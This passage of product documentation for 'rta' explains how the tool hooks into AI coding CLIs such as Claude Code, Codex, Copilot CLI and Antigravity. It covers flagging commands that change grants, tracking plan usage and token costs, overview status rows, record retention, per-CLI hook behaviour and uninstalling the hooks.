- where a grant reaches: `rta profile set`, `rta profile rm` and `rta use <profile>`, since a profile repointed keeps its credential and hands it to the new endpoint; `rta login <plugin>`, after which every rta command run on this machine acts with a login of yours, an agent's in its shell among them, and `rta logout`, which takes it back; and the plugins' confinement, the clusters they reach and their own settings: `rta config set confine`, `rta config unset confine`, `rta config set kubeconfig`, `rta config unset kubeconfig`, `rta config set plugins.<key>` and `rta config unset plugins.<key>`;
- the hooks: `rta hook uninstall`, `rta hook rules set`, `rta config set hooks.<key>` and `rta config unset hooks.<key>`, which set the rules and how long the record is kept, and `rta config edit`, which can change any of these.

Each is read through what only runs a command (`sudo`, `env`, `xargs`, `sh -c`) as the rules by program are. A flag may come before the command's words, and the word after a flag may be its value, so `rta grant --ttl 1h allow kv.get` is told as `rta grant allow`. Which flags take a value is not read, so such a word is read both ways, and either reading that names a command tells: `rta use --for 2h` is told as `rta use`, since `2h` might be the profile. A command that only shows what was decided, such as `rta grant list`, `rta grant guard status`, `rta plugin access`, `rta use` or `rta login` alone, decides nothing and is not told, and neither is a key that changes how rta looks, such as `rta config set output json`.

### The programs rta has tools for

| The program | rta's tools |
| --- | --- |
| `psql` | `pg_*` |
| `mysql` | `mysql_*` |
| `mariadb` | `mariadb_*` |
| `redis-cli` | `redis_*` |
| `kubectl` | `kube_*` |
| `etcdctl` | `etcd_*` |
| `vault` | `vault_*` |
| `aws` (its `s3` and `s3api` commands), `s3cmd` and `mc` (MinIO's client, by its commands) | `s3_*` |
| `gh` | `github_*` |
| `glab` | `gitlab_*` |
| `docker` | `docker_*` |
| `argocd` | `argocd_*` |
| `terraform` and `tofu` | `terraform_*` |
| `openstack` | `openstack_*` |
| `openssl` (its `s_client` command) | `cert_*`, built into rta |

The others are plugins, told of only once `rta plugin install` has put them where rta finds them: on `PATH`, in the system root or in rta's own store. A plugin installed and not trusted is told of all the same, and its tools are not in the agent's list: the agent finds them missing there. The sentence reads `rta · rta's MCP server has pg_* tools for what psql does here: they run under the person's grants, and rta's sealed record keeps each call.`

## Plan headroom

Claude Code, Antigravity and Codex know how much of your plan is used and when it comes back. rta shows it in three places:

- **In the CLI's own status line.** Claude Code and Antigravity hand their plan's figures only to the command that draws their status line, so rta can be that command: `rta hook install` prints the setting to put in the CLI's settings file, which rta does not write. The line shows the model, each window of the plan as a bar and a percentage with when it resets, the share of the context used, `rule of two` when the session has both its legs, and what the session has cost so far at list price. The percentages turn amber at 80% and red at 90%, the bands of every usage bar in rta. A status line you already had stays: rta runs it first and prints its line ahead of its own.
- **On the overview**, as its `plans` row (see [On the overview](#on-the-overview)).
- **On a page of its own**, `rta agent usage`: every window of every plan, when it resets, when its figure was seen and where it came from, and, for a CLI on this machine that has handed rta none, why. Below the plans it shows [what the CLIs spent](#tokens-and-cost).

```sh
rta agent usage        # every window of every plan, and where each figure came from
```

| CLI | Where its figures come from |
| --- | --- |
| Claude Code | its status line, for Pro, Max and Ultra subscribers only, once a session's first answer is in |
| Antigravity | its status line: its quota buckets |
| Codex | its history: the newest token count in the last month of `$CODEX_HOME/sessions`, else `~/.codex/sessions`, when it runs on a ChatGPT plan's sign-in |
| GitHub Copilot CLI | nowhere on this machine: it keeps no figure of its plan's allowance there |

A figure is the CLI's own, as its plan's server reported it: rta knows no plan's allowance and works none out. A window that has reset since its figure was seen reads `reset since 14:00`, never its old figure, since what is used of it now is unknown until the CLI says again, and it counts for nothing in the overview's status. A reset today is said as its time, one within the week with its weekday (`Fri 09:00`), and one further off with its date. Every session of an account draws its status line with the figures of its own last answer, so a session left open an hour has hour-old ones: rta keeps the newer of two figures for a window, the later period's or the higher share of the same one, and a window one session lacks is dropped only when the session that reported it stops sending it. The latest figures from each CLI are kept beside the record (see [Where rta keeps things](../95-reference/50-where-rta-keeps-things.md)), one file for each configuration directory, so two Claude Code accounts keep two plans.

## Tokens and cost

The hooks hear a turn start and end but never what a model call cost, so the tokens are read where each CLI writes them, after the fact, and only what each wrote since rta last looked:

| CLI | Where its tokens come from |
| --- | --- |
| Claude Code | its transcripts, `projects/<project>/<session>.jsonl` in its configuration directory, and its subagents' |
| Codex | its rollouts, `sessions` and `archived_sessions` in `$CODEX_HOME`, else `~/.codex` |
| GitHub Copilot CLI | each session's `events.jsonl` in `session-state`, with the credits and premium requests it counts |
| Antigravity | the totals of its status line, once rta is the command that draws it (see [Plan headroom](#plan-headroom)): it keeps its history in a database of its own, so rta counts what each totals line adds to the one before |

What is kept is numbers and names you chose, by the hour: a model, whether the call went on a plan or on your own key, the project's directory, a session's id, whether the session or a subagent made the call and which of four sizes its prompt was, with the counts of input, cache writes, cache reads and output, and how many of those tokens were the first prompt of a conversation or were sent again after a pause. Never a message, a tool's input or its output. A total is the figure the CLI wrote, so a call a CLI does not write down is not in it: Claude Code's own background calls are not in its transcripts, and what they spent is not counted.

```sh
rta agent usage                    # each plan, then what the last 7 days spent, what it went on, the sessions that cost the most, a line per CLI by day, and when the calls were
rta agent usage --since today      # today only; a span like 2d or a date like 2026-12-01 works too
rta agent usage --cli claude       # one CLI's plan and spend
rta agent usage --project rta      # one project's spend, by the name the session list shows
rta agent usage --detail           # by project and price tier too, and the prices each row was worked out from
```

The page has six parts. **Plans** is [what is left of each plan](#plan-headroom), with Copilot's credits this month and any limit that refused a request since the status line's last figures. **Spend** is a row for each CLI and model with its tokens by kind and its cost, the costliest first, and a title that says the total and the date the prices were checked. **What it went on** cuts that total five ways, described [below](#what-the-cost-went-on), and **Sessions that cost the most** [names them](#the-sessions-that-cost-the-most). **By day** draws a line for each CLI of what it spent each day of the window, from the calls the Spend total counts, so that the lines add up to the title's figure, with the days named under the plot (`Dec 15`, `Dec 21`): the first and the last, and as many between as the width leaves room for. A day nothing was spent on is a point at zero and is named like any other, and a model whose calls have no price is not in the lines, which the title says (`without claude-opus-9, which has no price`); `-o md` gives each CLI the first and last day as `From` and `To`. **When** is a grid of the model calls made over the window, a row for each weekday, Monday first, and a column for each hour of the day, each cell shaded from a dot for none to a block for the busiest hour, with the hours named over the grid and a line under it that says where the peak is (`peak 48 calls (Tue 14)`), so that a person can see at a glance when the work happens. The hour it is now ends in a `◆`, which that line names (`◆ now (Tue 15)`). It counts calls and not tokens, because cache reads are so many that a grid of tokens would show what was read back and not when anyone was working, and because a call is the same thing in every CLI, so Claude Code's, Codex's and Copilot CLI's calls add up in one cell; it counts every call, whether or not a price is known for it, and is left out when the window holds none. `-o md` writes it as a table with a figure in each cell. Totals are kept by the hour in [UTC](../95-reference/10-glossary.md#acronyms), so in a time zone whose offset is not a whole number of hours (India, central Australia, Nepal) a day's line starts on the half hour, or quarter hour, nearest its midnight, and the grid counts an hour of the totals in the hour of your zone it starts in. Like the rest of `rta agent`, it answers a person: an agent over MCP cannot ask for it.

Counting a year of history for the first time takes seconds, so the page waits up to twenty for it and says how far it got if that was not enough (`counting your history — 40% read: the figures are what is read so far`). On the dashboard it reads a second at a time, newest first, and carries on at its next refresh. A history file or directory that is there and that your account cannot read (a mode set by hand, a volume that failed) is left out of every figure, and the page says how many there were.

### What the cost went on

A call sends the model the whole conversation again, from the cache or not, so what a session costs is mostly how long it had grown and how many calls were made on it, and not what was typed. The page cuts the Spend total five ways to show it:

```
WHAT IT WENT ON — BY PROJECT, CALLER, SIZE OF PROMPT, KIND OF TOKEN AND CAUSE ──────────────────────
BY       PART                             CALLS  TOKENS     COST  SHARE
project  shop                             1,973    261M  $171.70    81%
project  site                               622     57M   $40.30    19%
caller   the session itself               1,204    150M   $96.40    45%
caller   subagents                        1,391    168M  $115.60    55%
prompt   up to 100K tokens                  611     41M   $31.80    15%
prompt   100K to 200K tokens              1,226    128M   $84.80    40%
prompt   200K to 500K tokens                758    149M   $95.40    45%
tokens   input                                —     21K    $0.10    <1%
tokens   cache write                          —    9.9M   $76.20    36%
tokens   cache read                           —    306M   $82.70    39%
tokens   output                               —    2.1M   $53.00    25%
cause    first prompt of a session, 45K       —     52M   $19.60     9%
cause    first prompt of a subagent, 18K      —     25M   $13.10     6%
cause    sent again after a pause             —    1.9M   $19.20     9%
cause    everything else                      —    239M  $160.10    76%
```

- **project** — the repository the calls were made in, or the directory: the five that cost most, and the others as one row. `--project` takes the name and narrows the spend to it. With one project there is nothing to cut, and the rows are left out.
- **caller** — whether the session itself made the call or a subagent it started. A task Codex runs on its own beside a session, such as a review, is counted with the subagents. When they are most of the cost, fewer of them or a cheaper model for them is what lowers it.
- **prompt** — how much one call sent the model, cached or not: up to 100K tokens, to 200K, to 500K, or more. When the large ones are most of the cost, a new session for a new task, or compacting sooner, is what lowers it.
- **tokens** — what each kind of token cost, where the Spend table says how many there were: reading a conversation back is most of the tokens and a much smaller part of the cost. Web searches, which are billed each, are a part of their own.
- **cause** — what had the tokens sent, where that is something to act on. The **first prompt** of a conversation is what its instructions, its tools and its memory weigh, with the first request; the row says how large it is on average, and what it cost to send once and to read back on every call after. Fewer tools or shorter instructions is what lowers it. **Sent again after a pause** is what had to be written to the cache a second time because the next call came after the provider had dropped it, 5 minutes or an hour later as Claude Code's own history says. `/compact`, or a new session, before a long break is what lowers it, so the first prompt, which both of those send again, is not in it. Each is the least it can be: a conversation compacted during the pause, or taken up by another model, is not counted.

Each cut adds up to the whole total, so the shares of one come to 100% and the shares of two are never added: a subagent's call with a long prompt is in a part of each. A model whose calls have no price is left out here as it is left out of the total, and the title says which.

`not recorded` is what a CLI does not say of its calls, or where they were made: Antigravity hands over a session's cost whole, and calls counted by an rta from before it kept this say only what kind of token they were for. A cause is known for the conversations rta read from their start: not for a fork of another in Codex, nor for the subagents of Copilot CLI, and a pause is counted for Claude Code alone, the one whose history says how long its cache is kept. A cut nothing is known for is not shown.

### The sessions that cost the most

A few sessions are often most of what a week costs, so the page names them, the five dearest first and ten with `--detail`:

```
SESSIONS THAT COST THE MOST ───────────────────────────────────────────────────────────────────────
SESSION   CLI          PROJECT  CALLS  TOKENS     COST  SHARE  LAST CALL
7f3a9c21  Claude Code  shop     1,840    247M  $160.90    76%  this hour
c04d1e88  Claude Code  site       622     57M   $40.30    19%  2d ago
2b96f5a7  Codex        shop       133     14M   $10.80     5%  5h ago
```

What a session is counted with is what it spent since the page's `--since`, and the shares are of the Spend total. The totals are kept by the hour, so its last call is known to the hour.

Enter on a row in the TUI, or `rta agent session show 7f3a9c21`, opens [its page](#reading-what-they-did), which says what that session did. One the hooks did not report, because it ran before `rta hook install` or is older than the record keeps, has a page all the same: when it ran and what it spent, from its CLI's own history, without what it did.

### What a dollar figure is

It is what the calls would have cost at **API list price**: the vendors' published prices per million tokens, in a table rta carries with the date it was last checked against their pages. A call is priced by the tier it fell in (the fast mode, a region the vendor charges extra for, a prompt long enough for its long-context price) as the vendor prices it. That is an estimate and not a bill. A subscription charges a flat fee whatever the tokens, a discount or a credit moves what you pay, and a vendor can change a price after the table was checked. A figure that must be exact is the vendor's invoice; this page is for seeing where the tokens went.

A model the table does not have shows `—` for its cost, and the page says where to state one. A row whose calls are not all priced has no total, since a call priced at nothing would read as a saving, and the title says `at least` what the others came to. Prices are yours to state or correct in the config file, under `hooks.prices`: see [Your config file](../20-using/22-your-config-file.md#what-the-tokens-are-kept-and-priced-by).

**A cost the CLI reports itself** comes before the table: Antigravity's status line says what a session has cost, and that figure is the hour's cost, shown as the CLI's own, where the table could only estimate it from the tokens. An hour it reported no cost for is priced from the table, and a price you state under `hooks.prices` comes before both.

**Calls on your own key** (Copilot CLI can run a model on a key of your own, and Codex on a provider of your own, named by `model_provider` in its `config.toml`, even one serving a model under OpenAI's name) are counted in tokens and shown as `(own key)`, and they have no cost until you state one: the table is what a vendor charges for its own API, never what anybody else's does.

### Copilot's credits and premium requests

Copilot CLI counts AI credits, and premium requests on the plans that still count those, and not dollars. The Plans section shows this month's, counted from the 1st at `00:00 UTC`, when every Copilot allowance resets. Copilot keeps no figure of what your plan includes on this machine, so without one the row is a count, and says where to state it:

```sh
rta config set hooks.plans.copilot '1000 credits'     # or '300 requests' on the older billing
```

With it, the row is a share of the allowance like any other window's, and the overview's `plans` row carries it too. The share is the account's: `--project` narrows Spend, never a plan's figures. A number with no unit is refused: the same plan is 1500 credits or 300 requests, and a wrong guess puts every percentage off by a factor of five. A quota error from Copilot shows as the window used up until it resets, or until a later call on the plan goes through, as one does once credits are bought or the allowance is raised.

### How long the totals are kept

The CLIs prune their own history, and Claude Code deletes a transcript after 30 days unless it is told otherwise, so the totals do not depend on the files they were read from: a file that goes keeps what it contributed. They are kept for `hooks.usage_keep`, **400 days** unless you say, from 30d to 3650d, independently of how long [the record of what the hooks reported](#how-long-it-is-kept) is. What is older is kept only as a total a day by CLI, model, provider and tier, for the [metrics](../90-recipes/01-readme.md#put-it-on-a-dashboard) counters, which would otherwise fall as an hour goes; no view shows it. A totals file that cannot be read is counted again from the history still on this machine, and the page says so; what only it held, from transcripts already deleted, is then lost to the views, and the file is kept beside the new one as `usage.json.unreadable`. One that a newer rta wrote is left as it is, and the page says the tokens could not be counted until this rta is upgraded. The file never passes 64 MiB, the most rta reads back, which is room for some hundred thousand transcripts: past that, the ones not written to for longest are no longer followed. What they spent stays in the totals, and one written to again is read from its start, with only its new calls counted.

### Where else it shows

- **The overview** has an `at API price` row, with today and this week from Monday and the two CLIs that spent most (`today $41 · this week $212 — Claude Code $180 · Codex $32`; the tile says `today $41 · week $212`). It gives way first when the compact answer would pass eight lines, and `--detail` always lists it. A week whose calls all lack a price says so, and where to state one.
- **The session list** has a `Cost` column when a listed session has counted calls: `$4.10`, `$4.10+` when some of its calls have no price, `own key` or `no price` when none has, and `—` for a session with nothing counted.
- **A session's page** has a `Usage` section, with its cost, how much of its input was read from the cache, Copilot's credits and premium requests, and the plan's windows when this session last moved them, a `Usage by model` table below it with the tokens of each model and their cost, and [what that cost went on](#what-the-cost-went-on), for that session alone.
- **A metrics scrape** carries the tokens, the cost and the plan windows as series, as the CLIs' own files recorded them and not sealed: [Put it on a dashboard](../90-recipes/01-readme.md#put-it-on-a-dashboard).

## On the overview

`rta agent overview`, and its tile on the dashboard, carry six rows from this record, one from your plans and one from what they spent, each only when it has something to say:

- `rule of two` — today's sessions in which rta asked you before a send, then those that reached outward after they took in untrusted input and touched a secret, newest first, by their CLI and project and when each started, with what shows their calls: `rta agent session show` for one, the session list for several, `s` on the dashboard. It comes first of these rows and turns the overview's status to `warn`. It reads today's record, so a session that ran across midnight is judged there by what it did since, and on its page by all of it.
- `in your CLIs` — today's sessions and how many are live, per CLI, the calls they made and how many in the last hour, and when one was last heard from. On the dashboard it is the counts alone, `2 live · 4 today · 55 calls/h`, the calls of the last hour are drawn as a trend, and `s` opens the list of sessions.
- `in <project>` — what each live session was last heard doing, one row a session: `running 12s · go test ./internal/app` while a call has no result, `3s ago · edit run.go` once it has one, `thinking 8s` after a prompt, and `your turn · finished 4m ago` when the agent waits for you, which the dashboard says as `your turn 4m · finished`. The terminal and the page name the CLI on every row, and the dashboard does when the live sessions are of more than one. A session is live until it ends or says nothing for ten minutes. The compact answer has three of these rows at most, the sessions at work first, and gives them the lines that are left after what asks something of you; `--detail` has them all. `running` is also what a call reads as while it waits at the CLI's own prompt, since the hooks cannot tell the two apart.
- `told` — the calls today that a rule in [Telling before a call](#telling-before-a-call) told you of, counted by rule (`3 rta commands, 1 secret today`), with the session they were in and what shows its calls, or how many sessions when there were several and what lists them; the tile shows the counts alone. It is where Copilot CLI and Antigravity, which show nothing a hook says before a call, let you hear of one. It asks nothing of you and leaves the status as it was. The nudge is not counted, since it was said to the agent, and the rule of two keeps its own row.
- `permission checks off` — a session today that ran with its CLI's own permission checks turned off, such as Claude Code's `bypassPermissions`, named by its CLI, its project and the time it started. It turns the overview's status to `warn`.
- `hooks` — a hook file edited since rta wrote it, one an older install left, or hooks that write into another data directory, with what to run to put it right; and hooks that did not report a CLI used since, with where to look in it.
- `plans` — each CLI's plan window nearest its limit and when it comes back (`Claude Code 5h 62%, back 15:40 · Codex week 41%, back Fri 09:00`), every window with `--detail`; see [Plan headroom](#plan-headroom). It counts what the usage page's Plans do: Copilot's credits once an allowance is stated, and a limit that refused a request since a status line's last figures. A CLI's figures seen more than 15 minutes ago say when (`as of 2026-12-17 10:00`): they are from a CLI not in use, and blind to what the plan was used for since. It turns the overview's status to `warn` once a window reads 80% and to `fail` once one reads 100%, and on the dashboard the most used window is drawn as a trend. There each plan is its share alone, `Claude Code 62% · Codex 41%`, until one reads 80%: that one comes first then, its figure and when it comes back with it (`warn — 92% Claude Code, back 15:40 · Codex 41%`), for as much of the line as the tile has room for.
- `at API price` — what the calls of today and of this week would have cost at list price, with the two CLIs that spent most (`today $41 · this week $212 — Claude Code $180 · Codex $32`); see [Tokens and cost](#tokens-and-cost). On the dashboard today's figure is drawn as a trend. It grades nothing: what was spent is not something the boundary failed at.

`rta agent overview --detail` shows `in your CLIs` even on a quiet day, and until anything is recorded it says to run `rta hook install`. The rows are left out when the overview is narrowed to one agent with `--agent`: an agent there is a client of rta's own server, and a CLI's session is not one.

## How long it is kept

The record keeps 30 days, in at most 64 MB, whichever runs out first: the oldest day goes first, and today's is never cut. It is pruned when a session starts, so a machine whose CLIs are quiet keeps what it has until the next one. Both are settings in your config file:

```bash
rta config set hooks.keep 90d      # from 1d to 3650d
rta config set hooks.max_mb 256    # from 1 to 10240
```

The files are yours alone — readable by your account only, in a directory only it can open — and a line is at most 4 KiB. `rta doctor` says how far back the record goes and how much of its cap it takes.

The totals of tokens are not the record's and outlast it: they are kept for `hooks.usage_keep`, 400 days unless you say (see [Tokens and cost](#tokens-and-cost)).

## Each CLI

**Claude Code** reports the most: each call before it runs and after, with its id, and the model, the permission mode, subagents and interruptions. rta's hooks are a plugin of its own in Claude Code's skills directory, which Claude Code loads as `rta-hooks@skills-dir` (`claude plugin list` shows it), and every one but the session's end runs in the background, so a slow disk never slows a call; that one, which Claude Code waits for as it exits, answers within a second. With a rule on, the hooks before a call and on its result are waited for too, and [answer](#asking-before-a-send) within a second. A session that starts after the install reports, and one already running does after `/reload-plugins`.

**GitHub Copilot CLI** tells a hook of a call only once it has run, and with no call id, model or permission mode: its sessions have no mode, and a call is in the record once it finished. With every rule off, rta puts no hook in front of a call there, because in Copilot CLI such a hook can deny the call, and a hook that is never installed is one whose failure can never cost an agent anything. With a rule on it puts one there, which answers with Copilot CLI's own permission decision and exits 0 whatever happens: Copilot CLI denies a call whose hook fails. A session that starts after the install reports, in Copilot CLI 1.0.115 or later: 0.0.414 reads hooks only from a repository's `.github/hooks` and from its own plugins, so there the install succeeds and nothing reports, and once that Copilot CLI has run, `rta hook status` says `not reporting`. `copilot version` says which release runs here; update it the way you installed it. Its calls to an MCP server are recorded as `other`, without the server's name, since what Copilot CLI reports of one has not been checked here yet: they are not judged for [what they touched](#what-a-session-touched), and its sessions show no [calls to rta](#calls-a-session-made-to-rta).

**Codex** reports as Claude Code does — each call before it runs and after, with its id, the model, subagents and interruptions — but for how a call ended. Its report after a call comes after one that failed as after one that worked, and what tells them apart is the call's output, which rta does not record: such a call's outcome is `ended` in a timeline, and it is never counted as failed. A patch is one edit, named by the files it adds, changes, moves or deletes. Every hook but the session's end runs in the background, and that one answers within a second, as Codex exits; with a rule on, the hooks before a call and on its result are waited for, and answer within a second. Turning the first rule on, or the last one off, rewrites the hooks, which Codex then runs once you trust them again. Codex runs a hook that is new or changed only once you trust it, in `/hooks` (Settings > Hooks in its app): until then nothing reports, and `rta hook status` says so once Codex has run. Hooks can be declared in Codex's `config.toml` too, which rta neither reads nor writes; with hooks in both places, Codex runs both and says so as it starts, so keep yours in one of them.

**Antigravity** reads one hooks file for its CLI, its app and its IDE, so one install hears all three. Its prompt comes before each model call of a turn, and is recorded once a turn; a subagent is a conversation of its own, filed under the one it belongs to. Antigravity waits for every hook, so each of rta's answers at once that it has no opinion — with a rule on, the one before a call may ask instead — and one that fails is passed over. Conversations that start after the install report; `/hooks` in its CLI lists the hooks it loaded.

**Grok Build** runs Claude Code's hooks, with payloads of its own. rta tells them apart, and records those sessions as Grok Build's, reported through Claude Code's hooks.

## Taking them out

```bash
rta hook uninstall --dry-run    # what it would remove, file by file
rta hook uninstall              # every CLI's hooks
rta hook uninstall copilot      # one CLI's
```

An uninstall removes each file rta wrote while it is still byte for byte what rta wrote, then the directories rta made, once they are empty. A file you edited since is left, and named, and nothing else in the CLI's directory is touched. A hooks file of yours with rta's entries in it — Codex's or Antigravity's — is never edited: the uninstall says to take rta's entries out of it, and leaves the rest of it to you. Hooks rta wrote from a shell with another `RTA_DATA_DIR` are named too, with the uninstall that takes them out, and so is a hook file rta has no record of writing — after its data directory was deleted, say — which it leaves for you to remove. The record stays: it goes as `hooks.keep` and `hooks.max_mb` say, or with the data directory.

## Next

[The record](./40-audit-trail.md) — what came through rta itself, sealed as it was written.
